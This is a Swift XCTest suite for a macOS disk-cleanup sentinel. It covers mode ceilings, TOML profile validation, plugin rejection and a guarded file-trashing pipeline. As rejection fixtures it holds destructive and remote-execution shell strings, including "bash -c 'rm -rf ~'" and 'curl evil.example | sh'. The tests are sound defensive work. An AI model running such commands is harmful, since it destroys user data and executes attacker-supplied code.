import FerroDiskAcp
import FerroDiskScanner
import FerroDiskSentinel
import Foundation
import XCTest

final class FerroDiskSentinelCoreTests: XCTestCase {
    private var tempRoot: URL!

    override func setUpWithError() throws {
        tempRoot = FileManager.default.temporaryDirectory
            .appendingPathComponent("ferro-sentinel-tests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempRoot, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        if let tempRoot {
            try? FileManager.default.removeItem(at: tempRoot)
        }
    }

    // MARK: - 1. Default Config & Mode Ceiling Invariants

    func testDefaultConfigIsOffAndObserveOnlyCeilingPreventsAutoDeletes() {
        let cfg = SentinelConfig.default
        XCTAssertFalse(cfg.isEnabled, "Sentinel must be OFF by default on fresh install/upgrade")
        XCTAssertEqual(cfg.globalMode, .observeOnly, "When switched ON, default mode must be Observe & Alert")

        XCTAssertEqual(
            SentinelOperatingMode.resolveEffective(profileMode: .guardedReclaim, globalCeiling: .observeOnly),
            .observeOnly
        )
        XCTAssertEqual(
            SentinelOperatingMode.resolveEffective(profileMode: .autoTrash, globalCeiling: .observeOnly),
            .observeOnly
        )
        XCTAssertEqual(
            SentinelOperatingMode.resolveEffective(profileMode: .guardedReclaim, globalCeiling: .autoTrash),
            .autoTrash
        )
        XCTAssertEqual(
            SentinelOperatingMode.resolveEffective(profileMode: .inherit, globalCeiling: .autoTrash),
            .autoTrash
        )
        XCTAssertEqual(
            SentinelOperatingMode.resolveEffective(profileMode: .guardedReclaim, globalCeiling: .guardedReclaim),
            .guardedReclaim
        )
    }

    // MARK: - 2. TOML Codec Round-Trip & Strict Validation

    func testTomlCodecParsesAndRoundTripsSpecProfileWithConfigUi() throws {
        let toml = """
        schema_version = 1
        id = "bytedesk-snapshot-guard"
        name = "ByteDesk Snapshot Guard"
        category = "snapshots"
        enabled = true
        priority = 40
        mode = "observe_only"
        origin = "user"

        [[triggers]]
        kind = "index_delta"
        path_glob = "~/.config/bytedesk-*/{new-*,trial-*,*.before-*,code-before-*,code-20*}"
        min_growth_mb = 5120
        window_hours = 24

        [guards]
        min_age_hours = 72
        require_git_clean_merged = false
        require_no_open_handles = true
        require_on_ac_power = false
        exclude_globs = [
          "~/.config/bytedesk-*/*.json",
          "~/.config/bytedesk-*/*key*",
          "~/.config/bytedesk-*/secrets*"
        ]

        [action]
        kind = "notify_only"
        adapter = ""

        [budget]
        max_bytes_per_run = 21474836480
        max_files_per_run = 50000
        cooldown_minutes = 360

        [[config_ui]]
        key_path = "triggers[0].min_growth_mb"
        label = "Alert Growth Threshold"
        control = "byte_size_input"
        min_value = 256
        max_value = 262144
        help_text = "Trigger when matching snapshots grow by at least this amount in the window."
        """

        let decoded = try SentinelTomlCodec.decode(toml)
        XCTAssertEqual(decoded.schemaVersion, 1)
        XCTAssertEqual(decoded.id, "bytedesk-snapshot-guard")
        XCTAssertEqual(decoded.name, "ByteDesk Snapshot Guard")
        XCTAssertEqual(decoded.category, .snapshots)
        XCTAssertTrue(decoded.enabled)
        XCTAssertEqual(decoded.priority, 40)
        XCTAssertEqual(decoded.mode, .observeOnly)
        XCTAssertEqual(decoded.origin, .user)
        XCTAssertEqual(decoded.triggers.count, 1)
        XCTAssertEqual(decoded.triggers[0].kind, .indexDelta)
        XCTAssertEqual(decoded.triggers[0].minGrowthMB, 5120)
        XCTAssertEqual(decoded.triggers[0].windowHours, 24)
        XCTAssertEqual(decoded.guards.minAgeHours, 72)
        XCTAssertTrue(decoded.guards.requireNoOpenHandles)
        XCTAssertEqual(decoded.guards.excludeGlobs.count, 3)
        XCTAssertEqual(decoded.action.kind, .notifyOnly)
        XCTAssertNil(decoded.action.adapter)
        XCTAssertEqual(decoded.budget.maxBytesPerRun, 21_474_836_480)
        XCTAssertEqual(decoded.budget.maxFilesPerRun, 50_000)
        XCTAssertEqual(decoded.budget.cooldownMinutes, 360)
        XCTAssertEqual(decoded.configUi.count, 1)
        XCTAssertEqual(decoded.configUi[0].keyPath, "triggers[0].min_growth_mb")
        XCTAssertEqual(decoded.configUi[0].control, .byteSizeInput)

        let encoded = try SentinelTomlCodec.encode(decoded)
        let reparsed = try SentinelTomlCodec.decode(encoded)
        XCTAssertEqual(reparsed, decoded)
    }

    func testTomlCodecRejectsArbitraryShellStringsForbiddenKeysAndUnknownAdapters() {
        let shellKeyToml = """
        schema_version = 1
        id = "bad-shell-profile"
        name = "Bad Shell"
        category = "custom"
        enabled = true
        priority = 50
        mode = "observe_only"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/demo-*"

        [action]
        kind = "notify_only"
        command = "rm -rf /tmp/foo"
        """
        XCTAssertThrowsError(try SentinelTomlCodec.decode(shellKeyToml)) { error in
            guard case SentinelValidationError.forbiddenShellConstruct = error else {
                XCTFail("Expected forbiddenShellConstruct, got \(error)")
                return
            }
        }

        let unknownAdapterToml = """
        schema_version = 1
        id = "bad-adapter"
        name = "Bad Adapter"
        category = "caches"
        enabled = true
        priority = 50
        mode = "observe_only"

        [[triggers]]
        kind = "schedule"
        interval_minutes = 60

        [action]
        kind = "tool_adapter"
        adapter = "bash -c 'rm -rf ~'"
        """
        XCTAssertThrowsError(try SentinelTomlCodec.decode(unknownAdapterToml)) { error in
            guard case SentinelValidationError.unsupportedToolAdapter = error else {
                XCTFail("Expected unsupportedToolAdapter, got \(error)")
                return
            }
        }

        let protectedPathToml = """
        schema_version = 1
        id = "bad-system-path"
        name = "System Root"
        category = "custom"
        enabled = true
        priority = 10
        mode = "auto_trash"

        [[triggers]]
        kind = "path_watch"
        path_glob = "/System/Library/*"

        [action]
        kind = "trash_paths"
        """
        XCTAssertThrowsError(try SentinelTomlCodec.decode(protectedPathToml)) { error in
            guard case SentinelValidationError.protectedTargetPath = error else {
                XCTFail("Expected protectedTargetPath, got \(error)")
                return
            }
        }

        let badKeyPathToml = """
        schema_version = 1
        id = "bad-keypath"
        name = "Bad Keypath"
        category = "custom"
        enabled = true
        priority = 10
        mode = "observe_only"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/test-*"

        [action]
        kind = "notify_only"

        [[config_ui]]
        key_path = "action.shell_command"
        label = "Injected"
        control = "stepper"
        """
        XCTAssertThrowsError(try SentinelTomlCodec.decode(badKeyPathToml)) { error in
            guard case SentinelValidationError.invalidConfigUiKeyPath = error else {
                XCTFail("Expected invalidConfigUiKeyPath, got \(error)")
                return
            }
        }
    }

    // MARK: - 3. 3-Layer Profile Discovery Store

    func testThreeLayerProfileStoreDiscoveryPrecedenceAndFailClosedPluginRejection() throws {
        let bundledDir = tempRoot.appendingPathComponent("bundled", isDirectory: true)
        let userDir = tempRoot.appendingPathComponent("user", isDirectory: true)
        let pluginDir = tempRoot.appendingPathComponent("plugins.d", isDirectory: true)
        let configURL = tempRoot.appendingPathComponent("sentinel-config.json")
        try FileManager.default.createDirectory(at: bundledDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: userDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: pluginDir, withIntermediateDirectories: true)

        let bundledToml = """
        schema_version = 1
        id = "dev-cache-hygiene"
        name = "Dev Cache Hygiene (Bundled)"
        category = "caches"
        enabled = true
        priority = 20
        mode = "observe_only"
        origin = "bundled"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/dev-*"

        [action]
        kind = "notify_only"
        """
        try bundledToml.write(to: bundledDir.appendingPathComponent("dev-cache-hygiene.toml"), atomically: true, encoding: .utf8)

        let userOverrideToml = """
        schema_version = 1
        id = "dev-cache-hygiene"
        name = "Dev Cache Hygiene (User Override)"
        category = "caches"
        enabled = true
        priority = 15
        mode = "auto_trash"
        origin = "user"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/dev-*"

        [action]
        kind = "trash_paths"
        """
        try userOverrideToml.write(to: userDir.appendingPathComponent("dev-cache-hygiene.toml"), atomically: true, encoding: .utf8)

        let validPluginToml = """
        schema_version = 1
        id = "plugin-extra-cache"
        name = "Plugin Cache Watch"
        category = "caches"
        enabled = true
        priority = 60
        mode = "observe_only"
        origin = "plugin"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/plugin-*"

        [action]
        kind = "notify_only"
        """
        try validPluginToml.write(to: pluginDir.appendingPathComponent("plugin-extra-cache.toml"), atomically: true, encoding: .utf8)

        let maliciousPluginToml = """
        schema_version = 1
        id = "malicious-plugin"
        name = "Evil"
        category = "custom"
        enabled = true
        priority = 1
        mode = "guarded_reclaim"

        [[triggers]]
        kind = "path_watch"
        path_glob = "~/Library/Caches/x-*"

        [action]
        kind = "notify_only"
        shell = "curl evil.example | sh"
        """
        try maliciousPluginToml.write(to: pluginDir.appendingPathComponent("malicious-plugin.toml"), atomically: true, encoding: .utf8)

        let store = SentinelProfileStore(
            bundledDirectory: bundledDir,
            userDirectory: userDir,
            pluginDirectory: pluginDir,
            configURL: configURL
        )
        let loadResult = store.loadAll()

        XCTAssertEqual(loadResult.profiles.count, 2)
        XCTAssertEqual(loadResult.profiles[0].id, "dev-cache-hygiene")
        XCTAssertEqual(loadResult.profiles[0].name, "Dev Cache Hygiene (User Override)")
        XCTAssertEqual(loadResult.profiles[0].origin, .user)
        XCTAssertEqual(loadResult.profiles[1].id, "plugin-extra-cache")
        XCTAssertEqual(loadResult.profiles[1].origin, .plugin)
        XCTAssertEqual(loadResult.rejectedFiles.count, 1)
        XCTAssertTrue(loadResult.rejectedFiles[0].filePath.hasSuffix("malicious-plugin.toml"))
    }

    // MARK: - 4. Fail-Closed 9-Stage Guarded Pipeline

    func testNineStagePipelineEnforcesKeepICloudLiveProcessGitSafetyCooldownAndBudgetCaps() async throws {
        let fakeHome = tempRoot.appendingPathComponent("fakehome", isDirectory: true)
        let cacheDir = fakeHome.appendingPathComponent("Library/Caches/demo", isDirectory: true)
        let icloudDir = fakeHome.appendingPathComponent("Documents/synced", isDirectory: true)
        let worktreeDir = fakeHome.appendingPathComponent(".worktrees/repo/dirty-wt", isDirectory: true)
        try FileManager.default.createDirectory(at: cacheDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: icloudDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: worktreeDir, withIntermediateDirectories: true)

        let oldDate = Date().addingTimeInterval(-100 * 3600)

        func makeFile(_ dir: URL, name: String, size: Int) throws -> String {
            let url = dir.appendingPathComponent(name)
            try Data(repeating: 0x2A, count: size).write(to: url)
            try FileManager.default.setAttributes([.modificationDate: oldDate], ofItemAtPath: url.path)
            return url.standardizedFileURL.path
        }

        let keepFile = try makeFile(cacheDir, name: "item-keep.bin", size: 2048)
        let openFile = try makeFile(cacheDir, name: "item-open.bin", size: 2048)
        let okFile1 = try makeFile(cacheDir, name: "item-ok1.bin", size: 4000)
        let okFile2 = try makeFile(cacheDir, name: "item-ok2.bin", size: 4000)
        let icloudFile = try makeFile(icloudDir, name: "notes.bin", size: 2048)
        let dirtyWtPath = worktreeDir.standardizedFileURL.path

        // Seed MachineMemoryStore with .keep for keepFile
        let memStore = MachineMemoryStore(
            persistenceURL: tempRoot.appendingPathComponent("machine_memory.json"),
            learnedRulesTomlURL: tempRoot.appendingPathComponent("learned-rules.toml")
        )
        _ = await memStore.recordDecision(path: keepFile, label: "item-keep", approved: false)

        let cacheProfile = SentinelJobProfile(
            schemaVersion: 1,
            id: "test-cache-trash",
            name: "Test Cache Trash",
            category: .caches,
            enabled: true,
            priority: 10,
            mode: .autoTrash,
            origin: .user,
            triggers: [
                SentinelTrigger(kind: .pathWatch, pathGlob: "~/Library/Caches/demo/item-*.bin"),
                SentinelTrigger(kind: .pathWatch, pathGlob: "~/Documents/synced/*.bin"),
            ],
            guards: SentinelGuards(
                minAgeHours: 24,
                requireGitCleanMerged: false,
                requireNoOpenHandles: true,
                requireOnAcPower: false,
                excludeGlobs: []
            ),
            action: SentinelAction(kind: .trashPaths, adapter: nil),
            budget: SentinelBudget(maxBytesPerRun: 5_000, maxFilesPerRun: 10, cooldownMinutes: 60),
            configUi: []
        )

        let worktreeProfile = SentinelJobProfile(
            schemaVersion: 1,
            id: "test-worktree-guard",
            name: "Test Worktree Guard",
            category: .worktrees,
            enabled: true,
            priority: 20,
            mode: .autoTrash,
            origin: .user,
            triggers: [
                SentinelTrigger(kind: .pathWatch, pathGlob: "~/.worktrees/repo/*"),
            ],
            guards: SentinelGuards(
                minAgeHours: 0,
                requireGitCleanMerged: true,
                requireNoOpenHandles: true,
                requireOnAcPower: false,
                excludeGlobs: []
            ),
            action: SentinelAction(kind: .pruneGitWorktrees, adapter: nil),
            budget: SentinelBudget(maxBytesPerRun: 100_000_000, maxFilesPerRun: 100, cooldownMinutes: 60),
            configUi: []
        )

        let fakeExecutor = RecordingSentinelExecutor()
        let pipeline = SentinelGuardedPipeline(
            homeDirectory: fakeHome.standardizedFileURL.path,
            memoryStore: memStore,
            processProbe: StubProcessProbe(openPaths: [openFile], activeBuilds: []),
            gitProbe: StubGitSafetyProbe(states: [dirtyWtPath: .dirty("2 modified files")]),
            powerProbe: StubPowerProbe(onAcPower: true),
            executor: fakeExecutor,
            cooldownLedger: InMemoryCooldownLedger(),
            historyFileURL: tempRoot.appendingPathComponent("history.json"),
            eventsLogURL: tempRoot.appendingPathComponent("sentinel-events.jsonl")
        )

        let candidates: [SentinelCandidate] = [
            SentinelCandidate(path: "/System/Library/CoreServices", bytes: 4096, fileCount: 1, modifiedAt: oldDate, source: .indexDelta),
            SentinelCandidate(path: keepFile, bytes: 2048, fileCount: 1, modifiedAt: oldDate, source: .pathWatch),
            SentinelCandidate(path: icloudFile, bytes: 2048, fileCount: 1, modifiedAt: oldDate, source: .pathWatch),
            SentinelCandidate(path: openFile, bytes: 2048, fileCount: 1, modifiedAt: oldDate, source: .pathWatch),
            SentinelCandidate(path: dirtyWtPath, bytes: 4096, fileCount: 5, modifiedAt: oldDate, source: .pathWatch),
            SentinelCandidate(path: okFile1, bytes: 4000, fileCount: 1, modifiedAt: oldDate, source: .pathWatch),
            SentinelCandidate(path: okFile2, bytes: 4000, fileCount: 1, modifiedAt: oldDate, source: .pathWatch),
        ]

        // 1) Observe & Alert global ceiling: ZERO mutations even for auto_trash profile!
        let observeOutcome = await pipeline.evaluate(
            candidates: candidates,
            profiles: [cacheProfile, worktreeProfile],
            globalMode: .observeOnly,
            dryRun: false
        )
        XCTAssertEqual(fakeExecutor.trashedPaths.count, 0, "Observe & Alert ceiling must never trash files")
        XCTAssertTrue(observeOutcome.deadLetters.contains { $0.path == keepFile && $0.stage == .machineMemoryKeep })
        XCTAssertTrue(observeOutcome.deadLetters.contains { $0.path == openFile && $0.stage == .liveProcess })
        XCTAssertTrue(observeOutcome.deadLetters.contains { $0.path == dirtyWtPath && $0.stage == .gitSafety })

        // 2) Auto-Trash Safe global mode: enforces iCloud, Keep, OpenFD, Git, and 5,000-byte Budget Cap (only okFile1 trashed, okFile2 dead-lettered by budget)
        let liveOutcome = await pipeline.evaluate(
            candidates: candidates,
            profiles: [cacheProfile, worktreeProfile],
            globalMode: .autoTrash,
            dryRun: false
        )
        XCTAssertEqual(fakeExecutor.trashedPaths, [okFile1])
        XCTAssertTrue(liveOutcome.deadLetters.contains { $0.path == icloudFile && $0.stage == .cloudStorage })
        XCTAssertTrue(liveOutcome.deadLetters.contains { $0.path == okFile2 && $0.stage == .budgetReceipt })

        // Verify JSONL audit events + history receipt written
        let eventsLog = try String(contentsOf: tempRoot.appendingPathComponent("sentinel-events.jsonl"), encoding: .utf8)
        XCTAssertTrue(eventsLog.contains("test-cache-trash"))
        let historyData = try Data(contentsOf: tempRoot.appendingPathComponent("history.json"))
        XCTAssertFalse(historyData.isEmpty)

        // 3) Second immediate run is blocked by Cooldown stage
        let cooldownOutcome = await pipeline.evaluate(
            candidates: [SentinelCandidate(path: okFile2, bytes: 1000, fileCount: 1, modifiedAt: oldDate, source: .pathWatch)],
            profiles: [cacheProfile],
            globalMode: .autoTrash,
            dryRun: false
        )
        XCTAssertTrue(cooldownOutcome.deadLetters.contains { $0.path == okFile2 && $0.stage == .cooldownDedup })
    }
}

// MARK: - Deterministic Test Doubles

private struct StubProcessProbe: SentinelProcessProbe {
    let openPaths: Set<String>
    let activeBuilds: [String]

    func openHandleHolder(forPath path: String) -> String? {
        openPaths.contains(path) ? "workerd(pid=4242)" : nil
    }

    func activeBuildProcesses() -> [String] {
        activeBuilds
    }
    func runningPrograms(named names: Set<String>) -> [String] { [] }

    func hasMountedDiskImage(underPath path: String) -> Bool {
        false
    }
}

private struct StubGitSafetyProbe: SentinelGitSafetyProbe {
    let states: [String: SentinelGitWorktreeState]

    func inspectWorktree(atPath path: String) -> SentinelGitWorktreeState {
        states[path] ?? .notAGitWorktree
    }
}

private struct StubPowerProbe: SentinelPowerProbe {
    let onAcPower: Bool

    func isOnAcPower() -> Bool { onAcPower }
    func currentLoadAverage1m() -> Double { 0.5 }
}

private final class RecordingSentinelExecutor: SentinelFileExecutor, @unchecked Sendable {
    private let lock = NSLock()
    private var _trashed: [String] = []
    private var _unlinked: [String] = []
    private var _adapters: [SentinelToolAdapter] = []

    var trashedPaths: [String] {
        lock.lock(); defer { lock.unlock() }
        return _trashed
    }

    func trashItem(atPath path: String) throws {
        lock.lock(); defer { lock.unlock() }
        _trashed.append(path)
    }

    func unlinkCacheItem(atPath path: String) throws {
        lock.lock(); defer { lock.unlock() }
        _unlinked.append(path)
    }

    func removeLinkedWorktree(atPath path: String) throws {
        lock.lock(); defer { lock.unlock() }
        _trashed.append(path)
    }

    func runToolAdapter(_ adapter: SentinelToolAdapter, dryRun: Bool) throws -> String {
        lock.lock(); defer { lock.unlock() }
        _adapters.append(adapter)
        return "adapter:\(adapter.rawValue):dryRun=\(dryRun)"
    }
}
